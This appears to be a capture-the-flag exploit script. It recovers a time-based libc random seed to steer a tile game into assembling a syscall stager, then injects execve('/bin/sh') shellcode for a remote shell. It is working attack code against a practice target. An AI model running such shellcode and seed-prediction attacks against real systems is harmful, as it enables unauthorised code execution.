from pwn import *
import ctypes


context.arch = 'amd64'
context.os = 'linux'
libc = ctypes.CDLL("libc.so.6")

p = remote("chall.lac.tf", 31338)
connect_time = int(time.time())
# p = context.elf = './chall'

data = p.recvuntil(b"1) Swap a tile").decode()
actual_hand = []
for line in data.split('\n'):
  line = line.strip()
  if line.startswith('|') and '+' not in line:
    parts = line.split('|')
    for part in parts:
      part = part.strip()
      if len(part) == 2:
        actual_hand.append(int(part, 16))

target = list(asm("""
  xor edi, edi
  mul edi
  mov dh, 0x10
  push 0x1337000e
  pop rsi
  syscall
"""))

seedFound = False
for offset in range(0,10):
  for sign in [0, -1, 1]:
    seed = connect_time + (offset * sign if offset else 0) # srand(time(NULL))
    if offset == 0 and sign != 0:
      continue
    
    libc.srand(seed)
    predicted = [libc.rand() & 0xFF for _ in range(14)]

    if predicted == actual_hand:
      log.success(f"Seed: {seed} found with offset: {seed-connect_time:+d}")
      seedFound = True;
      break
  if seedFound:
    break
  
rand_seq = [libc.rand() & 0xFF for _ in range(10000)]

matches = sum(1 for a, b in zip(actual_hand, target) if a == b)

plan = []
hand = list(actual_hand)
remaining = {}
for i in range(14):
  if hand[i] != target[i]:
    remaining[i] = target[i]

i = 0
while remaining and i < len(rand_seq):
  next_val = rand_seq[i]
  i += 1

  matched = None
  for idx, needed in remaining.items():
    if needed == next_val:
      matched = idx
      break

  if matched is not None:
    plan.append(matched)
    hand[matched] = next_val
    del remaining[matched]
  else:
    burn = next(iter(remaining))
    plan.append(burn)
    hand[burn] = next_val
    if hand[burn] == remaining.get(burn, None):
      del remaining[burn]

payload = b""
for tile_idx in plan:
  payload += b"1\n"
  payload += f"{tile_idx}\n".encode()
payload += b"2\n"

p.send(payload)
p.recvuntil(b"TRIPLE WORD SCORE!")

p.send(asm("""
  xor esi, esi
  mul esi
  push rax
  mov rbx, 0x68732f6e69622f
  push rbx
  push rsp
  pop rdi
  mov al, 59
  syscall
"""))

p.interactive()